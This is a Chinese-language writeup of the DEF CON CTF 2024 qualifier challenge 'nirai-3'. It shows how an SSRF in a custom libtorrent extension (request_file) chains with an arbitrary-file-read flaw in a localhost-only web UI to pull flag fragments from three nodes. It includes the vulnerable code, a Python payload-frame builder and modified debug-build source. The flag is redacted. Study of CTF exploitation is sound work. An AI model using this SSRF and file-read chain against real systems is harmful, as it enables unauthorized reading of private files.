# Nirai 3 — DEF CON CTF 2024 Qualifier Writeup

## 题目信息
- 比赛：DEF CON CTF 32 Qualifier 2024（Nautilus Institute）
- 题目：nirai-3（nirai 系列的第 3 个 flag，"Flag 3"）
- 类别：misc / p2p / libtorrent / web / reversing
- 描述：*Unfortunately, you are stuck in 2016... More IP addresses for you to investigate: `198.58.97.108`, `45.33.90.133`, and `172.233.129.94`. Obtain a flag as the proof of your investigation!*
- 提示：先解 nirai-2（逆向 `libtorrent-rasterbar.so` 理解 `ni_exchangeflag` 扩展协议）。
- 完整 flag：`***REDACTED***`（由三个节点各持有一段 `/flag_chunk`，拼接得到）

> 题目官方源码与作者说明已开源在 `Nautilus-Institute/quals-2024` 仓库 `nirai/` 目录。本 writeup 综合官方 README、`EXPLOITS.md` 与附件源码整理。

---

## 1. 架构与攻击面

nirai 系列同时存在两个客户端实现：
- **nirai-cpp**：C++ 客户端（torrenting + webUI）。
- **nirai-py**：Python 客户端（`app.py`，基于 `libtorrent` + `http.server`）。

两者都加入同一个 **私有 bootstrap torrent**（swarm），并加载同一个自定义 libtorrent 扩展 **`ni_exchangeflag`**（扩展消息索引 `9`）。该扩展在 `ni_exchangeflag.cpp` 中实现，随 libtorrent 编译进 `libtorrent-rasterbar.so`。

nirai-3 部署了 **3 个 nirai-py 节点**（IP 见描述），每个节点的关键配置：

| 文件 | 含义 | nirai-3 节点 |
|------|------|--------------|
| `/web_server` | 启用 web UI | 存在 |
| `/webui_bind_global` | web 绑定 `0.0.0.0` | **不存在**（仅 `127.0.0.1`，外部不可达） |
| `/web_server_port` | 端口 | `8000` |
| `/web_server_user` / `/web_server_password` | 凭据 | 均空 |
| `/debug` | 启用扩展的 remote-debug | **存在** |
| `/exchange_flag` | 启用 flag 交换 | 不存在 |
| `/flag_chunk` | 该节点持有的 flag 分片 | 存在（3 个节点各持一段） |

完整 flag 被切成 3 段，分别放在 3 个节点的 `/flag_chunk` 中。三段拼接即为完整 flag（每段都远小于 512 字节，单次 `piece 0` 即可取回）。

### 两个核心漏洞

1. **nirai-py web UI 的任意文件读取（"path traversal"）**
   `app.py` 的 `MyHttpRequestHandler.do_GET` 实现了 `download?file=<path>`，会直接读取本地文件。它只对 `..` 做了黑名单过滤、并把开头的 `/` 剥掉当成相对路径，但因为 nirai-py 进程的 CWD 是 `/`，传 **绝对路径**（如 `/flag_chunk`）在剥掉前导 `/` 后变成相对名 `flag_chunk`，仍解析到根目录下的 `/flag_chunk`。即：只要路径里不含 `..`，就能用绝对路径读任意文件。
   ```python
   if path.startswith("download?file="):
       real_path = path[15:]
       if ".." in real_path:              # 仅过滤 ".."
           ... "Attacking attempt detected."
       if real_path.startswith("/"):     # 剥掉前导 /
           real_path = real_path[1:]
       ...
       if os.path.isfile(real_path):     # CWD=/ 时 → /flag_chunk
           with open(real_path, "rb") as f: ...
   ```
   但该 web UI 只绑定 `127.0.0.1:8000`，外部无法直接访问 —— 需要一个 SSRF 把请求"打进"本机。

2. **`ni_exchangeflag` 扩展的 SSRF（remote debug / `request_file`）**
   扩展消息 `request_file`（`msg_type=3`）让对端按 `file_path` 取文件并回传。校验只拒绝：空、以 `/` 开头、含 `..` 的路径。**但 `http(s)://...` URL 不命中任何一条**，于是 `write_file_packet` 调用 `parse_url` → `http_get(host, port, target)` 让目标节点从自己内部发起一次 HTTP GET：
   ```cpp
   // request_file 校验
   if (file_path.empty() || file_path[0] == '/') return dont_have_file;
   if (file_path.find("..") != std::string::npos) return dont_have_file;
   // 否则交给 write_file_packet：
   bool is_url = parse_url(file_path, components);   // http://127.0.0.1:8000/... 命中
   if (is_url) content = http_get(components.host, components.port, components.target, 11);
   file_chunk = content.substr(0, 512);              // 每片最多 512 字节
   ```
   `http://127.0.0.1:8000/download?file=/flag_chunk` 因此能命中目标节点自己的 localhost web UI，再由 web UI 的任意文件读取取回 `/flag_chunk`，最后通过 `send_file`（`msg_type=4`）扩展消息回传给攻击者。

> 双向前提：节点（`/debug` 存在）在扩展握手中会通告 `debugging_enabled=1`；同时节点也只在**对端**也通告 `debugging_enabled=1` 时，才会服务收到的 `request_file`。因此攻击者自己的客户端也必须通告 `debugging_enabled=1`（见第 4 节）。

---

## 2. 解题流程总览

1. 逆向 `libtorrent-rasterbar.so`（nirai-2 附件）或直接读 `ni_exchangeflag.cpp`（nirai-3 附件），理解 `ni_exchangeflag` 扩展协议（bencode 消息格式）。
2. 加入 bootstrap torrent swarm，与 3 个官方节点建立 BT peer 连接，完成扩展握手。
3. 向每个节点发送 `request_file`，`file_path = http://127.0.0.1:8000/download?file=/flag_chunk`，`piece = 0`。
4. 接收节点回的 `send_file`，取出 body（即该节点的 `/flag_chunk` 分片，最多 512B）。
5. 对 3 个节点各取一段，按顺序拼接 → 完整 flag。
6. 提交 flag（最多 3 次校验机会）。

---

## 3. `ni_exchangeflag` 扩展协议（逆向要点）

扩展通过 BitTorrent 的 `msg_extended`（消息 ID `20`）承载，扩展 ID 为 `9`（`extension_index = 9`，握手字典 `m -> ni_exchangeflag: 9`）。握手字典还带：
- `has_flag`：对端是否持有 `/exchange_flag`（nirai-3 节点为 0）。
- `debugging_enabled`：对端是否启用 `/debug`（nirai-3 节点为 1）。

消息体为 bencode 字典，键：

| `msg_type` | 名称 | 说明 |
|------------|------|------|
| 0 | `request` | 请求 flag（piece 须为魔数 `0x31337a`） |
| 1 | `send_flag` | 返回（经变换后的）flag |
| 2 | `dont_have` | 无 flag |
| 3 | `request_file` | 请求文件/URL，带 `file_path`、`piece` |
| 4 | `send_file` | 返回文件分片（≤512B），body 附在 bencode 之后 |
| 5 | `dont_have_file` | 无文件 |

**`request_file` 报文构造**（攻击者发给节点）：
```python
# bencode dict: d8:msg_typei3e9:file_path<len>:<URL>5:piecei0ee
payload = bencode({
    b"msg_type": 3,
    b"file_path": b"http://127.0.0.1:8000/download?file=/flag_chunk",
    b"piece": 0,
})
# BT 帧: [length:4][0x14=extended][0x09=ni_exchangeflag][payload]
frame = len(payload).to_bytes(4, "big") + b"\x14\x09" + payload
```

**`send_file` 响应解析**（节点回给攻击者）：bencode 字典后紧跟原始文件分片。解析时先 `bdecode(body)` 得到字典与字典长度 `len`，则分片为 `body[len:]`（截到 512B）。

> flag 变换（仅 nirai-2 用到，nirai-3 不用）：`m_flag[i] = (((flag[i]<<2)|(flag[i]>>6))&0xff) ^ (0xcc + i*2)`；逆变换 `k=enc[i]^(0xcc+i*2); flag[i]=((k>>2)|(k<<6))&0xff`。nirai-3 走 `request_file`，返回的是明文分片，不需要该变换。

---

## 4. 推荐实现：用 nirai-cpp DEBUG 构建复现（官方 EXPLOITS.md 指定方式）

官方 `EXPLOITS.md` 对 nirai-3 只写了一句：**"Use the DEBUG build binary of nirai-cpp."** 步骤如下。

`ni_exchangeflag.cpp` 顶部有：
```cpp
// NI-TODO: Comment out this define for production release
// #define CTF_DEBUGGING 1
```
开启 `CTF_DEBUGGING` 后会激活三条关键逻辑：

a) **`maybe_send_file_request()`**（自动向"开 debug 的对端"发 `request_file`）。源码默认 URL 是占位：
```cpp
#ifdef CTF_DEBUGGING
    if (m_message_index != 0
        && m_sent_filerequests.size() < 2
        && m_pc.debugging_enabled()          // 对端(节点)开 debug
        && aux::time_now() > m_filerequest_limit)
    {
        int piece = 0;
        std::string file_path("http://neverssl.com/");   // ← 改这里
        m_sent_filerequests.push_back(std::make_pair(file_path, piece));
        write_file_packet(msg_t::request_file, file_path, piece);
    }
#endif
```
**把它改成目标 URL**：
```cpp
std::string file_path("http://127.0.0.1:8000/download?file=/flag_chunk");
```

b) **`send_file` 接收分支**会调用 `received_file()`，把收到的分片打印+hex dump 出来：
```cpp
#ifdef CTF_DEBUGGING
    case msg_t::send_file:
        ...
        m_tp.received_file(*this, body.subspan(len), file_path, piece);
#endif
// received_file: std::cout << "FILE FILE FILE received! " << size << content;  并 hex dump
```

c) 节点侧（nirai-py 节点）也跑这个 .so：因为节点有 `/debug`，其 `tick()` 里 `while (m_pc.debugging_enabled() ...)` 服务分支生效；只要攻击者客户端在握手里也通告 `debugging_enabled=1`（即攻击者本地也建一个 `/debug` 文件），节点就会真的去 `http_get` 那个 URL 并回 `send_file`。

完整复现步骤：

1. 取 nirai-2 提供的 libtorrent 源/补丁，或直接用 `ni_exchangeflag.cpp`+`.hpp` 重新编 `libtorrent-rasterbar.so`，编译时 **取消注释 `#define CTF_DEBUGGING 1`**。
2. 在 `ni_exchangeflag.cpp` 的 `maybe_send_file_request` 中把 `http://neverssl.com/` 改成 `http://127.0.0.1:8000/download?file=/flag_chunk`，重编 `.so`。
3. 编 nirai-cpp 客户端（nirai-1/nirai-2 附件 `main.cpp`/`Makefile`，定义 `NIRAI_FLAG_1` 即可，user_agent 不影响 nirai-3）：`g++ -O2 main.cpp webui.cpp utils.cpp -DNIRAI_FLAG_1 -I<libtorrent include> -std=c++17 -ltorrent-rasterbar -L<libtorrent build> -o nirai-cpp-dbg`。注意不要 `strip`（保留调试符号/输出）。
4. 在运行目录建一个空 `/debug` 文件（让本客户端握手里 `debugging_enabled=1`）。
5. 运行 `./nirai-cpp-dbg`，它加入 bootstrap swarm，自动与 3 个官方节点互连、互发 `request_file`。
6. 控制台会陆续打印 `FILE FILE FILE received! ...` 及 hex，每个节点回一段。收集 3 段、按节点顺序拼接 → 完整 flag。

> 节点之间会自然交换 `peer_info`，运行一段时间即可同时连上 3 个目标 IP。

---

## 5. 替代实现：自写 libtorrent / 原生 BT 客户端

若不便重编 libtorrent，可自写最小客户端（Python `libtorrent` 绑定不直接支持自定义扩展插件，更现实的是用 C++ 写一个最小 `torrent_plugin`，或直接手搓 BT 线协议）。要点：

- 用 `BOOTSTRAP`（base64）torrent 加入 swarm（torrent 私有位为 1，扩展才会被加载）。
- 完成 BT 握手后发 `ext_handshake`（消息 20，id 0），字典里带 `m:{ni_exchangeflag:9}`、`has_flag:0`、`debugging_enabled:1`。
- 解析对端 `ext_handshake`，记录 `ni_exchangeflag` 的消息 id（对端可能是 9）。
- 向每个目标 IP:port 发 `request_file`（`msg_type=3`），`file_path=http://127.0.0.1:8000/download?file=/flag_chunk`，`piece=0`。
- 读回 `msg_extended` 帧：若 `msg_type=4`（`send_file`），取 bencode 字典之后的字节即该节点 `/flag_chunk` 明文分片。`http_get` 已 `substr(0,512)`，单段足够。

每个节点返回内容即为各自的 flag 分片（顺序由部署决定，可对照分片是否以 `flag{***REDACTED***}` 结尾来排列）。

---

## 6. 关键 URL 与命令速查

- SSRF 目标 URL（发给每个 nirai-3 节点）：
  `http://127.0.0.1:8000/download?file=/flag_chunk`
- 直连 web UI（仅本机有效，用于本地调试 nirai-py 行为）：
  `curl 'http://127.0.0.1:8000/download?file=/flag_chunk'`
- 三个节点 IP：`198.58.97.108`、`45.33.90.133`、`172.233.129.94`（BT 监听端口见 swarm，默认 9999/2377 等，由 peer 发现）。

## 7. Flag

三段拼接后得到：

```
***REDACTED***
```

（由 3 个节点 `/flag_chunk` 各取一段拼接；分片 1 以 `flag{***REDACTED***}` 结尾，据此确定顺序与完整性。）

## 8. 失败教训（避免重蹈覆辙）

- 不要尝试 `curl` 直连节点 web UI：它绑定 `127.0.0.1`，外部不可达；必须通过 `ni_exchangeflag` 的 `request_file` 做 SSRF。
- `request_file` 的 `file_path` 不能以 `/` 开头、不能含 `..`，但 `http://` URL 合法 —— 这正是绕过点，别把精力放在构造 `..` 或绝对本地路径上（会被 `dont_have_file` 拒绝）。
- 攻击者客户端必须通告 `debugging_enabled=1`（本地放 `/debug` 文件），否则节点不会服务 `request_file`。
- 每个分片 ≤512B，`piece=0` 一次取完；无需多片拼装逻辑。